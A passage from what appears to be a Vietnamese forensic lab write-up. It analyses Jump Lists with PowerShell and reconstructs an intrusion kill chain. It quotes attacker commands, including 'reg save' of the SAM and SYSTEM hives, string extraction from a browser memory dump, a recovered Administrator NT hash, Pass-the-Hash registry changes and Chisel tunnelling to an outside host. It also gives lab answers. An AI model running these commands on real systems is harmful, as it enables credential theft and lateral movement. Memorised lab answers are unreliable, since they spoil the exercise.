.\\LECmd.exe -d "C:\\Users\\Administrator\\Desktop\\Start Here\\Artifacts\\WKSTN-01\\uploads\\auto\\C%3A\\Users\\Administrator\\AppData\\Roaming\\Microsoft\\Windows\\Recent" --csv "C:\\Output\\Q20\\WKSTN-01\\LECmd"
```

**JLECmd – phân tích AutomaticDestinations:**

```powershell
.\\JLECmd.exe -d "C:\\Users\\Administrator\\Desktop\\Start Here\\Artifacts\\WKSTN-01\\uploads\\auto\\C%3A\\Users\\Administrator\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\AutomaticDestinations" --csv "C:\\Output\\Q20\\WKSTN-01\\Automatic"
```

**JLECmd – phân tích CustomDestinations:**

```powershell
.\JLECmd.exe -d "C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01\uploads\auto\C%3A\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\CustomDestinations" --csv "C:\Output\Q20\WKSTN-01\Custom"
```

Chạy lần lượt đủ hết cho cả 3 máy được cấp artifacts.

![image.png](image%2042.png)

```jsx
$root = "C:\Output\Q20"

$results = @()

$files = Get-ChildItem $root -Recurse -Filter "*AutomaticDestinations.csv"

foreach ($file in $files) {

    $hostName = if ($file.FullName -match "WKSTN-0[123]") {
        $matches[0]
    }

    $rows = Import-Csv $file.FullName

    foreach ($r in $rows) {

        $path = [string]$r.LocalPath

        if ([string]::IsNullOrWhiteSpace($path)) {
            $path = [string]$r.Path
        }

        if ($path -notmatch '^[A-Za-z]:\\') {
            continue
        }

        # Exclude folder-only entries
        if ([string]$r.FileAttributes -match "Directory") {
            continue
        }

        $time = [datetime]::MinValue

        if (-not [datetime]::TryParse(
            [string]$r.LastModified,
            [ref]$time
        )) {
            continue
        }

        if ($time.Date -ne [datetime]"2026-06-21") {
            continue
        }

        if ($time.TimeOfDay -lt [timespan]"13:15:00" -or
            $time.TimeOfDay -gt [timespan]"13:40:00") {
            continue
        }

        $results += [PSCustomObject]@{
            Host            = $hostName
            LastModified    = $r.LastModified
            InteractionCount = $r.InteractionCount
            FullPath        = $path
            FileAttributes  = $r.FileAttributes
            AppIdDescription = $r.AppIdDescription
        }
    }
}

$results |
    Sort-Object Host, LastModified |
    Export-Csv "$root\_Combined\Attacker_Access_Timeline.csv" `
        -NoTypeInformation -Encoding UTF8

$results |
    Sort-Object Host, LastModified |
    Format-Table Host, LastModified, InteractionCount, FullPath -AutoSize

Write-Host "`nTotal matching entries: $($results.Count)"
Write-Host "Distinct full paths: $(($results.FullPath | Sort-Object -Unique).Count)"
```

1. Xác định thời điểm hoạt động

Đối chiếu thời gian ghi nhận trong Jump Lists với các sự kiện đăng nhập và hoạt động tìm kiếm bằng File Explorer đã xác định ở Q19.

| Workstation | Khoảng thời gian hoạt động (UTC) | Bằng chứng đối chiếu |
| --- | --- | --- |
| WKSTN-01 | 13:18:54 – 13:21:24 | Phiên Administrator và hoạt động WordWheelQuery |
| WKSTN-02 | 13:23:09 – 13:25:54 | Hoạt động tìm kiếm file của Administrator |
| WKSTN-03 | 13:29:25 – 13:33:12 | Hoạt động tìm kiếm file của Administrator |

Các mốc thời gian trên tương ứng với thời điểm ghi nhận gần nhất của key `WordWheelQuery` trong NTUSER.DAT:

- WKSTN-01: `13:21:16 UTC`
- WKSTN-02: `13:25:47 UTC`
- WKSTN-03: `13:33:11 UTC`

Điều này giúp khoanh vùng các mục Jump List liên quan đến hoạt động thu thập dữ liệu của attacker.

2. Trích xuất và lọc các đường dẫn file

Các CSV được xuất từ LECmd và JLECmd được tổng hợp bằng PowerShell để tự động trích xuất các đường dẫn đầy đủ.

Quá trình lọc được thực hiện theo các tiêu chí:

- Ưu tiên các trường `LocalPath` và `Path` chứa đường dẫn tuyệt đối đến file.
- Sử dụng `FileAttributes` để loại bỏ các bản ghi chỉ đại diện cho thư mục.
- Đối chiếu trường `LastModified` để giữ lại các mục có hoạt động trong khoảng thời gian điều tra từ `13:15–13:40 UTC`.
- Kết hợp dữ liệu từ cả ba workstation.

Ngoài ra, trường `InteractionCount` được giữ lại để tham khảo số lần tương tác với từng mục, nhưng không sử dụng số lần tương tác để tính số lượng file.

3. Loại bỏ các đường dẫn trùng lặp

Sau khi lọc, kết quả thu được gồm **102 Jump List entries** phù hợp với khoảng thời gian điều tra.

Tuy nhiên, cùng một file có thể xuất hiện nhiều lần trong Jump Lists hoặc được ghi nhận trên nhiều workstation. Vì vậy, tiến hành chuẩn hóa đường dẫn, không phân biệt chữ hoa và chữ thường, sau đó loại bỏ các đường dẫn trùng nhau trên toàn bộ kết quả.

![image.png](image%2043.png)

Các đường dẫn được ghi nhận chủ yếu thuộc những nhóm dữ liệu tài chính và dự án FIFA, bao gồm báo cáo tài chính, hóa đơn, hợp đồng nhà cung cấp, hồ sơ đấu thầu, tài liệu đề xuất hợp tác và các bảng phân tích giá.

Kết quả cho thấy attacker đã chủ động tìm kiếm và truy cập các tài liệu quan trọng trên ba workstation thay vì thu thập toàn bộ dữ liệu một cách indiscriminate.

→ **Answer: `51`**

# Tổng quan Attack Kill Chain

## 1. Initial Access – Xâm nhập ban đầu

Attacker lợi dụng chiến dịch lừa đảo trực tuyến **GHOST STADIUM**, sử dụng các quảng cáo Facebook và website giả mạo dịch vụ FIFA 2026 để dụ người dùng tải xuống phần mềm độc hại.

Nhân viên `omar.hassan` đã truy cập domain `fifa.tax` và tải executable:

```
FIFA2026_FanID_Verifier_v2.1.exe
```

Vào `2026-06-21 11:42 UTC`, người dùng thực thi file trên workstation `WKSTN-01`, tạo điều kiện cho attacker xâm nhập hệ thống từ tài khoản người dùng thông thường.

## 2. Execution & Discovery – Thực thi và trinh sát

Sau khi payload được thực thi, attacker tiến hành reconnaissance trên `WKSTN-01` dưới ngữ cảnh `MAROMALIX\omar.hassan`.

Các lệnh như `whoami`, `whoami /all`, `dir /s /b` và `wmic product get name,version` được sử dụng để xác định danh tính, quyền hiện tại, tìm kiếm file liên quan đến credentials và thu thập thông tin phần mềm.

Attacker tiếp tục kiểm tra các trình duyệt đang chạy bằng:

```bash
tasklist /v | findstr /i "edge chrome firefox brave iexplore"
```

Sau khi xác định Microsoft Edge đang hoạt động, attacker triển khai `EdgeSavedPasswordsDumper.exe` để thu thập thông tin đăng nhập đã lưu.

Sysmon Event ID 10 ghi nhận công cụ truy cập process `msedge.exe` với PID `13424`, thông qua quyền truy cập `0x1410`.

## 3. Credential Access – Thu thập thông tin xác thực

Sau hoạt động đánh cắp credentials ban đầu, attacker tiếp tục thu thập dữ liệu từ trình duyệt bằng cách tạo browser-memory dump trên `WKSTN-01`.

File dump được đổi tên và di chuyển vào thư mục Edge Default để ngụy trang dưới tên `Bookmarks`:

```
C:\Users\omar.hassan\AppData\Local\Microsoft\Edge\User Data\Default\Bookmarks
```

MFT ghi nhận file có kích thước bất thường `664,177,534 bytes` (~633 MB). Các bản ghi USN Journal xác nhận quá trình rename/move của file.

Attacker sử dụng:

```powershell
.\strings.exe -n 8 .\Bookmarks > creds.txt
```

để trích xuất các chuỗi có thể đọc được từ memory dump.

Phân tích nội dung bằng Autopsy và Keyword Search đã phát hiện thông tin đăng nhập Notion được lưu trong ghi chú của nhân viên. Đây là nguồn credentials bổ sung giúp attacker tiếp cận dữ liệu làm việc bên ngoài thông tin đăng nhập trình duyệt.

## 4. Command and Control – Thiết lập kênh điều khiển

Attacker triển khai **Chisel** để tạo đường hầm mạng phục vụ truy cập từ xa vào hệ thống nội bộ.

Ban đầu, Chisel kết nối tới:

```
phantom-pipe-v49.sphinky.workers.dev
```

Sau đó, kết nối được chuyển sang:

```
18.199.178.251:8443
```

Attacker thiết lập remote port forwarding tới dịch vụ RDP trên `WKSTN-01` thông qua port `13389`, đồng thời bổ sung SOCKS forwarding trên port `13450`.

Những cấu hình này tạo điều kiện cho attacker truy cập các workstation nội bộ thông qua hạ tầng C2 đã thiết lập.

## 5. Privilege Escalation – Leo thang đặc quyền

Trên `WKSTN-01`, attacker thả và thực thi:

```
C:\Users\omar.hassan\Downloads\RoguePlanet.exe
```

Sysmon Event ID 7 ghi nhận executable này load DLL hợp lệ của Microsoft Defender:

```
C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26050.15-0\MpClient.dll
```

Hành vi được ghi nhận dưới kỹ thuật **T1574.002 – DLL Side-Loading**. Tuy nhiên, nỗ lực leo quyền ban đầu không thành công do Defender trên workstation có engine tương đối mới.

Attacker sử dụng PowerShell cmdlet:

```powershell
Get-MpComputerStatus | Select-Object *version, *updated, *age
```

để kiểm tra trạng thái bảo vệ và phiên bản Defender Engine.

Kết quả điều tra cho thấy:

| Workstation | AMEngineVersion |
| --- | --- |
| WKSTN-01 | `1.1.26050.11` |
| WKSTN-04 | `1.1.25040.1` |

Sau khi phát hiện `WKSTN-04` đang sử dụng Defender Engine cũ hơn, attacker chuyển sang workstation này và thực thi phiên bản công cụ khác:

```
C:\Users\omar.hassan\Desktop\RoguePlanetV2.exe
```

Lúc `13:05:35 UTC`, RoguePlanetV2 load `MpClient.dll` từ Defender Platform phiên bản `4.18.25040.2-0`.

Lần khai thác này thành công, tạo ra command shell chạy dưới quyền `NT AUTHORITY\SYSTEM`, PID `16360`.

Công cụ RoguePlanet được xác định có liên quan đến security researcher **Nightmare Eclipse**.

## 6. Credential Dumping – Thu thập credentials cấp hệ thống

Sau khi đạt quyền SYSTEM trên `WKSTN-04`, attacker tiến hành export hai registry hive quan trọng:

```bash
reg save HKLM\SAM C:\Users\omar.hassan\sam.hive
```

```bash
reg save HKLM\SYSTEM C:\Users\omar.hassan\sys.hive
```

Hai file `sam.hive` và `sys.hive` chứa dữ liệu cần thiết để trích xuất local account hashes từ SAM database.

Do lab không cung cấp disk artifacts của `WKSTN-04`, cặp SAM/SYSTEM từ `WKSTN-01` được sử dụng để phân tích offline và khôi phục NT hash của tài khoản Local Administrator (RID 500).

Kết quả trích xuất bằng Impacket `secretsdump`:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:82339ec21e37db0ea92d919a22a4fbad:::
```

NT hash của tài khoản Administrator được xác định là:

```
82339ec21e37db0ea92d919a22a4fbad
```

Phát hiện này phù hợp với giả thuyết attacker muốn khai thác việc sử dụng chung mật khẩu Local Administrator giữa các workstation để mở rộng phạm vi truy cập.

## 7. Persistence – Thiết lập duy trì truy cập

Trước khi tiếp tục di chuyển trong mạng nội bộ, attacker thiết lập persistence bằng tiện ích **NSSM (Non-Sucking Service Manager)**.

Một Windows service mang tên `AWSLiteAgent` được sử dụng để ngụy trang tiến trình Chisel.

Các hoạt động chính gồm:

- Gỡ service `AWSLiteAgent` hiện tại.
- Đăng ký lại service với executable `chisel.exe`.
- Cấu hình endpoint C2 và các tham số tunnel.
- Thiết lập service tự động khởi động cùng Windows bằng `SERVICE_AUTO_START`.

Việc sử dụng tên một service hợp lệ giúp hoạt động tunnel ít gây chú ý hơn và duy trì khả năng truy cập sau khi hệ thống khởi động lại.

## 8. Lateral Movement – Di chuyển ngang

Để hỗ trợ truy cập từ xa bằng local administrator credentials, attacker thay đổi hai registry values trên các workstation mục tiêu:

```
LocalAccountTokenFilterPolicy = 1
DisableRestrictedAdmin = 0
```

Các thay đổi này lần lượt vô hiệu hóa remote UAC token filtering đối với local administrator accounts và cho phép Restricted Admin mode cho RDP, hỗ trợ kịch bản Pass-the-Hash.

Sau khi thiết lập các điều kiện cần thiết, attacker sử dụng Remote Desktop để di chuyển qua các workstation:

| Workstation | User | Logon Type | Thời gian UTC |
| --- | --- | --- | --- |
| WKSTN-02 | omar.hassan | 10 | 12:51:10 |
| WKSTN-03 | omar.hassan | 10 | 12:51:24 |
| WKSTN-04 | omar.hassan | 10 | 12:58:50 |

Các kết nối này có Source IP `10.10.11.51`, trùng với địa chỉ IP của workstation ban đầu `WKSTN-01`.

Chuỗi sự kiện cho thấy attacker đã mở rộng phạm vi truy cập từ workstation bị xâm nhập ban đầu sang nhiều máy khác trong mạng nội bộ.

## 9. Collection – Tìm kiếm và thu thập dữ liệu

Sau khi có quyền truy cập bằng tài khoản local Administrator trên các workstation, attacker không thu thập toàn bộ dữ liệu một cách ngẫu nhiên mà sử dụng Windows File Explorer để tìm kiếm các tài liệu có liên quan đến mục tiêu.

Phân tích registry key `WordWheelQuery` trong `NTUSER.DAT` của Administrator trên ba workstation cho thấy ba từ khóa xuất hiện chung:

```
proposal
bid
FIFA
```

Đây là những từ khóa có liên hệ trực tiếp với dự án hợp tác thể thao và hồ sơ đấu thầu của Maromalix.

Để xác định những tài liệu thực tế được truy cập, tiến hành phân tích:

- Recent Items bằng LECmd.
- AutomaticDestinations Jump Lists bằng JLECmd.
- Các trường đường dẫn file và thời gian tương tác trong kết quả.

Sau khi đối chiếu thời gian hoạt động, loại bỏ folder-only entries và chuẩn hóa đường dẫn để loại bỏ các bản ghi trùng lặp giữa ba workstation, kết quả thu được:

| Chỉ số | Kết quả |
| --- | --- |
| Jump List entries phù hợp | 102 |
| Distinct full file paths | **51** |

Các file được truy cập bao gồm báo cáo tài chính, hóa đơn, hợp đồng nhà cung cấp, bảng phân tích giá, hồ sơ đánh giá đối tác, proposal và các tài liệu liên quan trực tiếp đến FIFA 2026 partnership.

Kết quả này cho thấy attacker đã chủ động tìm kiếm, lựa chọn và truy cập những tài liệu có giá trị đối với mục tiêu đánh cắp thông tin đấu thầu.

---

## Tổng kết diễn biến tấn công

Cuộc xâm nhập bắt đầu từ một chiến dịch phishing lợi dụng chủ đề FIFA 2026. Sau khi chiếm được `WKSTN-01`, attacker tiến hành reconnaissance, thu thập credentials từ trình duyệt và dữ liệu bộ nhớ, đồng thời thiết lập Chisel tunnel để duy trì khả năng truy cập từ xa.

Nỗ lực leo thang đặc quyền ban đầu bằng RoguePlanet trên `WKSTN-01` không thành công do Microsoft Defender sử dụng engine mới hơn. Attacker tiếp tục khảo sát mạng nội bộ, phát hiện `WKSTN-04` có Defender Engine phiên bản cũ và thực hiện lại kỹ thuật DLL side-loading bằng RoguePlanetV2. Lần này, attacker đạt được quyền SYSTEM.

Sau khi có đặc quyền cao, attacker thu thập SAM và SYSTEM registry hives, trích xuất thông tin xác thực của Local Administrator, thiết lập persistence thông qua NSSM và chuẩn bị các workstation cho hoạt động Pass-the-Hash và RDP lateral movement.

Trong giai đoạn cuối, attacker sử dụng File Explorer để tìm kiếm và truy cập có chủ đích các tài liệu chứa thông tin liên quan đến `proposal`, `bid` và `FIFA`. Phân tích Jump Lists trên ba workstation xác định được **51 đường dẫn file duy nhất** đã được truy cập.

Toàn bộ chuỗi hành vi cho thấy đây không phải một cuộc xâm nhập nhằm thu thập dữ liệu đại trà. Attacker đã kiên trì mở rộng quyền truy cập, xác định mục tiêu có giá trị và tập trung vào những tài liệu liên quan trực tiếp đến hồ sơ đấu thầu FIFA 2026 của Maromalix.

**Kết luận:** Các artifact đã thu thập cung cấp bằng chứng về quá trình xâm nhập, đánh cắp thông tin xác thực, leo thang đặc quyền, duy trì truy cập, di chuyển ngang và thu thập dữ liệu có chủ đích. Tuy nhiên, các bằng chứng hiện có chưa trực tiếp xác nhận thời điểm hoặc phương thức dữ liệu được truyền ra khỏi mạng Maromalix.